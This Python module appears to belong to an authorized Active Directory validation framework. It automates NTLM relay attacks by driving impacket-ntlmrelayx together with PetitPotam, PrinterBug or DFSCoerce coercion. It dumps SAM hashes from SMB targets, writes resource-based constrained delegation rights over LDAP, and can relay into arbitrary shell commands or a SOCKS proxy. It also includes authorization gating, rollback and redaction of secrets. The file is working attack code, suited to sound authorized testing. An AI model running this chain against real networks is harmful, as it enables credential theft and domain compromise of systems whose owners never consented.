"""NTLM-RELAY validation executor -- FULL (T1c-2), listener-based.

Encodes the NTLM-RELAY recipe as an
ntlmrelayx listener + coercion-trigger chain on the ADR-001
:class:`ProcessManager` chassis. Two operator-selectable modes:

* ``smb_sam`` (default) -- relay the coerced auth to a signing-off SMB target and
  dump its SAM:
      impacket-ntlmrelayx -t smb://<relay_target> -smb2support -l <lootdir>
  poll for complete SAM records in a **loot file** or the private listener
  stream (with successful relay-auth and dump-start markers) -> terminal ``replication_dump``,
  **READ-ONLY** (no AD write, no rollback).

* ``ldap_rbcd`` -- relay WebDAV NTLM over HTTP to LDAP. An explicit, existing
  delegate account prevents ntlmrelayx from creating a new computer. A raw LDAP
  preflight requires the coerced computer's RBCD attribute to be absent. The
  successful write is restored by deleting that attribute and reading it back.
  Unreadable or populated baselines stop before the listener starts.

Terminal: ``replication_dump`` (smb_sam) or ``rbcd_access`` (ldap_rbcd) -- both are
acceptable for the NTLM-RELAY facet. Only ``action_succeeded`` is positive;
``action_denied`` records a relayed session without a successful action. Failed
coercion, no session, and partial signals retain distinct incomplete outcomes.

The SMB SAM mode has an owned-lab, independently scored CLI handoff proof.
The LDAP RBCD mode has an independently scored ordinary CLI proof on an owned
AD lab with a verified absent baseline, RBCD write, rollback, and fixture cleanup.

Secrets rule: relayed SAM records are parsed from a loot file or private
listener stream and stored with host-local scope. No hash / SD content reaches
the receipt; the proof token is over public identifiers only.

Scoring identity (the operator-supplied proof-truth facet): NTLM-RELAY keys on
``{host_id}`` for operator-supplied hosts. ``target_identity`` resolves the
(overridable) ``relay_target`` host through ``config.host_aliases``.

The operator must supply a DNS name resolving to this listener from the coerced
host, a reachable HTTP port, an existing delegate account, and a rollback
identity with permission to remove the RBCD attribute.
"""
from __future__ import annotations

import re
import shlex
from pathlib import Path
from typing import Any, Optional

from ..recommend import ParamSpec, ParamValue, values
from .. import proof
from .. import netresolve
from ._reveal_common import dump_hashes
from .base import (SecretReveal, ValidationExecutor, ExecutorContext, StepRecord, RunResult,
                   redact_argv)
from .process_manager import poll_for_capture
from .coercion import COERCION_METHODS, coercion_trigger_argv
from .relay_rbcd import read_absent, restore_absent


RELAY_MODES = ("smb_sam", "ldap_rbcd")
# Recipe readiness belongs to the selected mode, not the technique name.
MODE_PROVEN = {"smb_sam": True, "ldap_rbcd": True}


def external_listener_spec() -> ParamSpec:
    return ParamSpec(
        name="external_listener", kind="free", recommended="", required=False,
        description="Operator-run ntlmrelayx endpoint (IP or IP:port). Empty uses "
                    "the in-process listener on NTLM-RELAY.",
        rationale="Dispatch coercion to the operator's listener; the operator holds the result.")


def external_listener_argv(relay_target, mode, lootdir, endpoint, *, action="", shell_cmd="",
                           delegate_from="", http_port=80):
    """Exact operator invocation; no listener is started by this helper."""
    if mode == "ldap_rbcd":
        argv = ["impacket-ntlmrelayx", "-t", f"ldap://{relay_target}",
                "--delegate-access", "--escalate-user", delegate_from,
                "--no-dump", "--no-da", "--no-acl", "--no-smb-server",
                "--http-port", str(http_port)]
    else:
        argv = ["impacket-ntlmrelayx", "-t", f"smb://{relay_target}", "-smb2support"]
        if action == "shell":
            argv += ["-c", shell_cmd] if shell_cmd else ["-i"]
        elif action == "crawl":
            argv += ["-socks"]
        else:
            argv += ["-l", str(lootdir)]
    if mode != "ldap_rbcd":
        argv += ["--no-http-server"]
    argv += ["--no-wcf-server", "--no-raw-server",
             "--no-rpc-server", "--no-winrm-server", "--no-mssql-server", "--no-rdp-server"]
    host, sep, port = endpoint.rpartition(":")
    if mode != "ldap_rbcd" and host and sep and port.isdecimal():
        argv += ["--smb-port", port]
    return argv


def external_relay_preview(ctx, relay_target, mode, victim, endpoint, *,
                           method="auto", action="", shell_cmd="",
                           delegate_from="", http_port=80) -> list[str]:
    listener = external_listener_argv(
        relay_target, mode, Path(ctx.output_dir) / "loot", endpoint,
        action=action, shell_cmd=shell_cmd,
        delegate_from=delegate_from, http_port=http_port)
    trigger = coercion_trigger_argv(
        method, victim, endpoint, ctx.config,
        auth_type="http" if mode == "ldap_rbcd" else "smb", http_port=http_port)
    preview = [f"Run on operator listener {endpoint}: {shlex.join(listener)}",
               "Fire coercion: " + shlex.join(redact_argv(trigger)),
               "Operator ntlmrelayx performs the action and holds the result; dispatch is not proof."]
    if action == "crawl":
        preview.append("Then crawl shares through that SOCKS proxy with SHARE-LOOT and its secrets finder.")
    return preview


def dispatch_external_coercion(ctx, victim, endpoint, method="auto", *,
                               auth_type="smb", http_port=80):
    """Fire once without starting, reading or stopping an in-process listener.

    Tool output stays runtime-only, including errors; only a fixed classification
    and public identifiers can reach the receipt.
    """
    Path(ctx.output_dir).mkdir(parents=True, exist_ok=True)
    argv = coercion_trigger_argv(method, victim, endpoint, ctx.config,
                                 auth_type=auth_type, http_port=http_port)
    res = ctx.runner.run(argv, timeout=ctx.config.tool_timeout_s, cwd=str(ctx.output_dir))
    fired = not (res.timed_out or res.error)
    steps = [StepRecord(name="external_listener", ok=True, note=f"Operator endpoint {endpoint}"),
             StepRecord(name="coerce_trigger", ok=fired, argv_display=redact_argv(argv),
                        returncode=res.returncode, note=f"method={method}")]
    return steps, "coercion_dispatched_external" if fired else "coerce_not_fired"


def external_dispatch_predicate(endpoint):
    return (f"Coercion was fired toward the operator's external listener {endpoint}; "
            "the operator's ntlmrelayx performs the action and holds the result")

# ---- listener output / artifact markers --------------------------------------
_RE_AUTH_LANDED = re.compile(
    r"(Authenticating against (?:ldap|smb)://|"
    r"Authenticating connection from [^\r\n]+ against (?:ldap|smb)://|"
    r"SMBD-Thread[^\n]*: (?:Received )?Connection from)",
    re.I)
_RE_RELAY_AUTH_FAILED = re.compile(
    r"Authenticating[^\r\n]+(?:ldap|smb)://[^\r\n]+\bFAILED\b", re.I)
_RE_RELAY_AUTH_SUCCEEDED = re.compile(
    r"Authenticating[^\r\n]+(?:smb|ldap)://[^\r\n]+\bSUCCEED\b", re.I)
_RE_SAM_DUMP_STARTED = re.compile(r"Dumping (?:local )?SAM hashes", re.I)
# Incomplete progress signals cannot establish a relayed session or a negative.
_RE_PARTIAL_SIGNAL = re.compile(
    r"(Authenticating|SMBD-Thread|Dumping SAM|Delegation rights|"
    r"Traceback|Exception|Address already in use)", re.I)
# ntlmrelayx wrote RBCD on the LDAP target (the --delegate-access success line).
_RE_RELAY_RBCD_OK = re.compile(
    r"(Delegation rights (modified|updated)|can now impersonate|"
    r"Enabled delegation to the target|wrote .*AllowedToActOnBehalfOf|"
    r"rbcd.*(written|added))", re.I)
# impacket-rbcd -action flush success marker.
def _short_name(host: str) -> str:
    return (host or "").split(".", 1)[0]


class NTLMRelayExecutor(ValidationExecutor):
    recovers_credentials = True
    technique = "NTLM-RELAY"
    technique_class = "relay"
    terminal_kind = "replication_dump"   # smb_sam default; ldap_rbcd -> rbcd_access
    mutating = False                     # smb_sam read-only; ldap_rbcd sets mutation.applied
    verified_recipe = True    # both in-process modes have independently scored lab proofs
    recipe_ref = ("NTLM-RELAY = ntlmrelayx listener + coercion -> relay; "
                  "smb_sam: -t smb:// -l <loot> -> complete SAM records from "
                  "loot or private listener output (replication_dump, read); "
                  "ldap_rbcd: HTTP WebDAV -> LDAP --delegate-access with existing account "
                  "-> RBCD write on coerced computer -> verified attribute restoration")

    def mutating_for(self, params: dict[str, ParamValue]) -> bool:
        return values(params).get("mode") == "ldap_rbcd"

    def verified_recipe_for(self, params: dict[str, ParamValue]) -> bool:
        v = values(params)
        mode = v.get("mode")
        if mode == "ldap_rbcd":
            delegate = str(v.get("delegate_from") or "")
            callback = str(v.get("callback_name") or "")
            victim = str(v.get("victim_dc") or "")
            return bool(MODE_PROVEN[mode]
                        and re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._-]{0,19}\$?", delegate)
                        and re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9.-]{0,252}", callback)
                        and not re.fullmatch(r"(?:\d{1,3}\.){3}\d{1,3}", callback)
                        and victim and not re.fullmatch(r"(?:\d{1,3}\.){3}\d{1,3}", victim)
                        and not v.get("external_listener"))
        return MODE_PROVEN.get(mode, False)

    # ---------------------------------------------------------------- params
    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        relay_target = finding.host or ""
        return [
            ParamSpec(
                name="relay_target", kind="target_host",
                description="The signing-off host we relay the coerced auth to "
                            "(smb_sam: SMB SAM dump; ldap_rbcd: the LDAP RBCD "
                            "target). Use its hostname.",
                recommended=relay_target,
                rationale="The host of the aranum relay-candidate finding (#66142).",
            ),
            ParamSpec(
                name="mode", kind="free",
                description="Relay mode: 'smb_sam' (relay->SMB, dump SAM, read-only) "
                            "or 'ldap_rbcd' (relay->LDAP, write RBCD, mutating).",
                recommended="smb_sam",
                rationale="SMB SAM dump is the read-only default; ldap_rbcd writes "
                          "RBCD and carries a verified rollback (ADR-001 D3).",
                choices=list(RELAY_MODES),
            ),
            ParamSpec(
                name="victim_dc", kind="target_host",
                description="The host to coerce so its auth is relayed. Defaults to "
                            "the relay target (self-relay), override to another "
                            "coercible host.",
                recommended=relay_target,
                rationale="The coerced principal that feeds the relay listener.",
            ),
            ParamSpec(
                name="listener_host", kind="target_host",
                description="Host our ntlmrelayx listener binds / the coercion points "
                            "back at. Empty = framework-managed on the local interface.",
                recommended="",
                rationale="Framework-managed by default; override for an operator-run "
                          "relay box (ADR-001 Decision 2).",
                required=False,
            ),
            ParamSpec(
                name="method", kind="free",
                description="Coercion vector feeding the relay (auto/petitpotam/"
                            "printerbug/dfscoerce).",
                recommended="auto",
                rationale="Coercer multiplexer by default (research 3.3).",
                choices=list(COERCION_METHODS),
            ),
            ParamSpec(
                name="delegate_from", kind="free", recommended="", required=False,
                description="Existing account to grant RBCD access to in ldap_rbcd mode. "
                            "Required for that mode; ntlmrelayx will not create an account.",
                rationale="The operator's controlled principal for the relay write.",
                validator=lambda value: (None if not value or re.fullmatch(
                    r"[A-Za-z0-9][A-Za-z0-9._-]{0,19}\$?", str(value))
                    else "expected a bare sAMAccountName"),
            ),
            ParamSpec(
                name="callback_name", kind="target_host", recommended="", required=False,
                description="DNS name that the coerced host resolves to the HTTP listener. "
                            "Required for ldap_rbcd; an IP literal may not send NTLM.",
                rationale="Operator-supplied listener DNS name, with no lab default.",
            ),
            ParamSpec(
                name="http_port", kind="free", recommended="80", required=False,
                description="Reachable HTTP listener port for ldap_rbcd WebDAV coercion.",
                rationale="80 is the standard WebDAV HTTP port; override for scope routing.",
                validator=lambda value: (None if str(value).isdecimal()
                    and 1 <= int(value) <= 65535 else "expected a TCP port 1-65535"),
            ),
            external_listener_spec(),
        ]

    def target_identity(self, ctx, finding, params: dict[str, ParamValue]) -> dict[str, Any]:
        # NTLM-RELAY facet keys on {host_id}: resolve the (overridable) relay target.
        relay_target = (params["relay_target"].value if "relay_target" in params else None) \
            or finding.host or ""
        return ctx.config.resolve_target_identity(relay_target)

    def steps_preview(self, ctx, finding, params) -> list[str]:
        v = values(params)
        mode = v.get("mode") or "smb_sam"
        listener = v.get("listener_host") or "<local>"
        relay = v["relay_target"]
        if v.get("external_listener"):
            return external_relay_preview(
                ctx, relay, mode, v.get("victim_dc") or relay,
                (v.get("callback_name") or v["external_listener"])
                if mode == "ldap_rbcd" else v["external_listener"],
                method=v.get("method") or "auto",
                delegate_from=v.get("delegate_from") or "",
                http_port=int(v.get("http_port") or 80))
        if mode == "ldap_rbcd":
            return [
                f"read raw RBCD attribute on {_short_name(v['victim_dc'])}$; "
                "require verified absence and a rollback-capable operator identity",
                f"start HTTP-only ntlmrelayx -t ldap://{relay} --delegate-access "
                f"--escalate-user {v.get('delegate_from') or '<required>'} "
                f"--http-port {v.get('http_port') or 80} on {listener}",
                f"WebDAV coerce ({v['method']}) {v['victim_dc']} -> "
                f"{v.get('callback_name') or '<required DNS name>'}",
                "poll for successful LDAP relay and RBCD-write marker (rbcd_access)",
                f"ROLLBACK: delete {_short_name(v['victim_dc'])}$ RBCD attribute; "
                "verify raw LDAP absence",
            ]
        return [
            f"start ntlmrelayx -t smb://{relay} -l <lootdir> on {listener}",
            f"coerce ({v['method']}) {v['victim_dc']} -> {listener}",
            "poll for SAM loot file or complete private listener SAM records "
            "(replication_dump; read-only, no rollback)",
            "stop listener",
        ]

    # ---------------------------------------------------------------- execute
    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        # Private recovery channel, populated before downstream proof/cleanup.
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact

        def finish_artifact(*args):
            artifact.update(self._artifact(*args))
            return artifact

        cfg = ctx.config
        v = values(params)
        relay_target = v["relay_target"]
        mode = v.get("mode") or "smb_sam"
        victim_dc = v.get("victim_dc") or relay_target
        listener_host = v.get("listener_host") or ""
        method = v.get("method") or "auto"
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)
        lootdir = out_dir / "loot"

        steps: list[StepRecord] = []
        errors: list[str] = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def record(name, argv, res, ok, note=""):
            steps.append(StepRecord(name=name, ok=ok, argv_display=redact_argv(argv),
                                    returncode=res.returncode if res else None, note=note))

        # Gate the active relay op (ldap_rbcd additionally mutates; gated once).
        verdict = ctx.authorizer.authorize(
            "relay", {"relay_target": relay_target, "mode": mode})
        if verdict == "denied":
            gate["classifier"] = "denied"
            gate["op"] = "relay"
            errors.append("gate_denied:relay")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        if verdict == "approved":
            gate["classifier"] = "approved"
            gate["op"] = "relay"

        delegate_from = v.get("delegate_from") or ""
        callback_name = v.get("callback_name") or ""
        http_port = int(v.get("http_port") or 80)
        coerced_account = f"{_short_name(victim_dc).upper()}$"
        if mode == "ldap_rbcd":
            if (not delegate_from or not callback_name
                    or re.fullmatch(r"(?:\d{1,3}\.){3}\d{1,3}", callback_name)
                    or re.fullmatch(r"(?:\d{1,3}\.){3}\d{1,3}", victim_dc)):
                errors.append("ldap_rbcd_requires_delegate_and_callback_name")
                return finish_artifact(steps, gate, mutation, None, False, errors)
            if cfg.retain_access:
                errors.append("ldap_rbcd_retention_unavailable")
                return finish_artifact(steps, gate, mutation, None, False, errors)
            baseline_absent = read_absent(ctx, coerced_account)
            record("baseline_coerced_rbcd", ["bloodyAD", "get", "object", coerced_account],
                   RunResult(returncode=0 if baseline_absent is not None else 1),
                   baseline_absent is True)
            if baseline_absent is not True:
                errors.append("ldap_rbcd_baseline_populated" if baseline_absent is False
                              else "ldap_rbcd_baseline_unreadable")
                return finish_artifact(steps, gate, mutation, None, False, errors)

        if v.get("external_listener"):
            endpoint = callback_name if mode == "ldap_rbcd" else v["external_listener"]
            steps, classification = dispatch_external_coercion(
                ctx, victim_dc, endpoint, method,
                auth_type="http" if mode == "ldap_rbcd" else "smb",
                http_port=http_port)
            terminal_fact = self._terminal_fact(
                cfg, relay_target, mode, classification, endpoint)
            return finish_artifact(steps, gate, mutation, terminal_fact, False, [classification])

        if not listener_host:
            listener_host = netresolve.routed_listener_ip(cfg.dc_ip)
        if not listener_host:
            errors.append("listener_address_unavailable")
            return finish_artifact(steps, gate, mutation, None, False, errors)

        # 1) start the ntlmrelayx listener (non-blocking).
        if mode == "ldap_rbcd":
            ctx._pending_teardown = {"rbcd_account": coerced_account}
            listener_argv = ["impacket-ntlmrelayx", "-t", f"ldap://{relay_target}",
                             "--delegate-access", "--escalate-user", delegate_from,
                             "--no-dump", "--no-da", "--no-acl", "--no-smb-server",
                             "--http-port", str(http_port),
                             "--no-wcf-server", "--no-raw-server",
                             "--no-rpc-server", "--no-winrm-server", "--no-mssql-server",
                             "--no-rdp-server"]
        else:
            lootdir.mkdir(parents=True, exist_ok=True)
            listener_argv = ["impacket-ntlmrelayx", "-t", f"smb://{relay_target}",
                             "-smb2support", "-l", str(lootdir),
                             "--no-http-server", "--no-wcf-server", "--no-raw-server",
                             "--no-rpc-server", "--no-winrm-server", "--no-mssql-server",
                             "--no-rdp-server"]
        try:
            handle = ctx.proc_manager.start(listener_argv, cwd=str(out_dir))
        except OSError as exc:
            record("start_listener", listener_argv, None, False, note=f"spawn failed: {exc}")
            errors.append("listener_start_failed")
            return finish_artifact(steps, gate, mutation, None, False, errors)
        record("start_listener", listener_argv, None, True,
               note=f"{mode} listener on {listener_host or '<local>'}")

        def capture_sam(listener_output=""):
            found = False

            def remember(reveal):
                local = SecretReveal(
                    reveal.technique, reveal.kind, reveal.principal, reveal.value,
                    auth_scope="local", auth_host=relay_target)
                if local not in artifact["_reveal"]:
                    artifact["_reveal"].append(local)

            for loot_file in sorted(lootdir.glob("*samhashes*")):
                try:
                    loot = loot_file.read_text(encoding="utf-8")
                except (OSError, UnicodeError):
                    continue
                for reveal in dump_hashes(self.technique, loot):
                    remember(reveal)
                    found = True
            if (_RE_RELAY_AUTH_SUCCEEDED.search(listener_output)
                    and _RE_SAM_DUMP_STARTED.search(listener_output)):
                for reveal in dump_hashes(self.technique, listener_output):
                    remember(reveal)
                    found = True
            return found

        # 2) fire the coercion trigger (synchronous) to feed the listener.
        try:
            trig_argv = coercion_trigger_argv(
                method, victim_dc,
                callback_name if mode == "ldap_rbcd" else listener_host, cfg,
                auth_type="http" if mode == "ldap_rbcd" else "smb",
                http_port=http_port)
            res = ctx.runner.run(trig_argv, timeout=cfg.tool_timeout_s, cwd=str(out_dir))
            fired = not (res.timed_out or res.error)
            record("coerce_trigger", trig_argv, res, fired,
                   note=f"method={method}" + ("" if fired else " (trigger did not run)"))

            # 3) poll for the mode-specific success (loot artifact / RBCD marker).
            if mode == "ldap_rbcd":
                success = lambda out: bool(_RE_RELAY_RBCD_OK.search(out)
                                           and _RE_RELAY_AUTH_SUCCEEDED.search(out))
            else:
                success = capture_sam
            output, captured = poll_for_capture(
                ctx.proc_manager, handle, success=success,
                interval_s=cfg.poll_interval_s, timeout_s=cfg.tool_timeout_s)
        finally:
            if mode == "smb_sam":
                capture_sam()
            final_out = ctx.proc_manager.stop(handle)

        output = output + "\n" + final_out  # runtime only; never serialized
        write_observed = bool(_RE_RELAY_RBCD_OK.search(output))
        captured = captured or (bool(write_observed and _RE_RELAY_AUTH_SUCCEEDED.search(output))
                                if mode == "ldap_rbcd" else capture_sam(output))
        if not fired:
            classification = "coerce_not_fired"
        elif captured:
            classification = "action_succeeded"
        elif _RE_RELAY_AUTH_FAILED.search(output):
            classification = "relay_auth_failed"
        elif _RE_AUTH_LANDED.search(output):
            classification = "action_denied"
        elif _RE_PARTIAL_SIGNAL.search(output):
            classification = "inconclusive"
        else:
            classification = "no_auth_landed"
        if classification != "action_succeeded":
            errors.append(classification)

        if mode == "ldap_rbcd":
            return self._finish_ldap_rbcd(ctx, cfg, v, relay_target, captured,
                                          write_observed, coerced_account,
                                          steps, errors, gate, mutation, record,
                                          classification)

        # smb_sam: complete SAM records are the proof (read-only, no rollback).
        record("sam_loot", listener_argv, RunResult(returncode=None), captured,
               note="complete SAM records recovered" if captured else "no SAM records recovered")
        terminal_fact = self._terminal_fact(cfg, relay_target, mode, classification)
        return finish_artifact(steps, gate, mutation, terminal_fact,
                              classification == "action_succeeded", errors)

    @staticmethod
    def _terminal_fact(cfg, relay_target, mode, classification, endpoint=""):
        # Only public identifiers and fixed outcome strings enter the proof.
        predicates = {
            "coercion_dispatched_external": external_dispatch_predicate(endpoint),
            "coerce_not_fired": "coercion trigger timed out or failed to run",
            "no_auth_landed": "no relayed session observed within the poll window (inconclusive)",
            "action_denied": "relayed session observed but the requested action did not succeed",
            "relay_auth_failed": "authentication reached the relay target but was rejected",
            "action_succeeded": "RBCD write observed" if mode == "ldap_rbcd"
                                else "complete SAM records recovered (read-only)",
            "inconclusive": "partial listener signal without a confirmed outcome (inconclusive)",
        }
        return proof.build_terminal_fact(
            "rbcd_access" if mode == "ldap_rbcd" else "replication_dump",
            ok=classification == "action_succeeded",
            predicate=predicates[classification],
            proof_token=proof.proof_token("NTLM-RELAY", cfg.domain, relay_target,
                                          mode, classification),
            extra={"mode": mode, "mode_proven": MODE_PROVEN[mode],
                   "relay_target": _short_name(relay_target),
                   "classification": classification})

    # ------------------------------------------------- ldap_rbcd finish + rollback
    def _finish_ldap_rbcd(self, ctx, cfg, v, relay_target, captured,
                          write_observed, coerced_account,
                          steps, errors, gate, mutation, record, classification) -> dict:
        record("relay_rbcd_write", ["impacket-ntlmrelayx", "--delegate-access"],
               RunResult(returncode=None), write_observed,
               note="RBCD write observed" if write_observed else "no RBCD write observed")
        if not write_observed:
            # A listener marker may be missed, but the pre-registered teardown
            # remains until a fresh raw LDAP read proves the baseline unchanged.
            if read_absent(ctx, coerced_account) is True:
                ctx._pending_teardown = None
                terminal_fact = self._terminal_fact(cfg, relay_target, "ldap_rbcd", classification)
                return self._artifact(steps, gate, mutation, terminal_fact, False, errors)
            mutation["applied"] = True
            rollback = self.teardown(ctx, {"rbcd_account": coerced_account})
            mutation["rollback"] = rollback
            mutation["dirty"] = rollback["verified"] is not True
            if mutation["dirty"]:
                errors.append("rollback_unverified")
            terminal_fact = self._terminal_fact(cfg, relay_target, "ldap_rbcd", classification)
            return self._artifact(steps, gate, mutation, terminal_fact, False, errors)

        # The relay WROTE RBCD on the coerced computer -> verified restoration.
        mutation["applied"] = True
        rollback = self.teardown(ctx, {"rbcd_account": coerced_account})
        mutation["rollback"] = rollback
        mutation["dirty"] = rollback["verified"] is not True
        record("rollback_rbcd_restore", ["bloodyAD", "set", "object", coerced_account],
               RunResult(returncode=0 if rollback["verified"] else 1),
               rollback["verified"] is True)
        if mutation["dirty"]:
            errors.append("rollback_unverified")
        else:
            ctx._pending_teardown = None

        terminal_fact = self._terminal_fact(cfg, relay_target, "ldap_rbcd", classification)
        # Complete = relay wrote RBCD AND the rollback was performed (its verification
        # is scored by the rollback guard, not a completeness condition).
        complete = (mutation["rollback"]["performed"]
                    and classification == "action_succeeded")
        return self._artifact(steps, gate, mutation, terminal_fact, complete, errors)

    def teardown(self, ctx: ExecutorContext, obligation: dict) -> dict:
        return restore_absent(ctx, obligation["rbcd_account"])

    @staticmethod
    def _artifact(steps, gate, mutation, terminal_fact, complete, errors) -> dict:
        return {"steps": [s.as_step() for s in steps], "gate": gate,
                "mutation": mutation, "terminal_fact": terminal_fact,
                "complete": complete, "errors": errors}
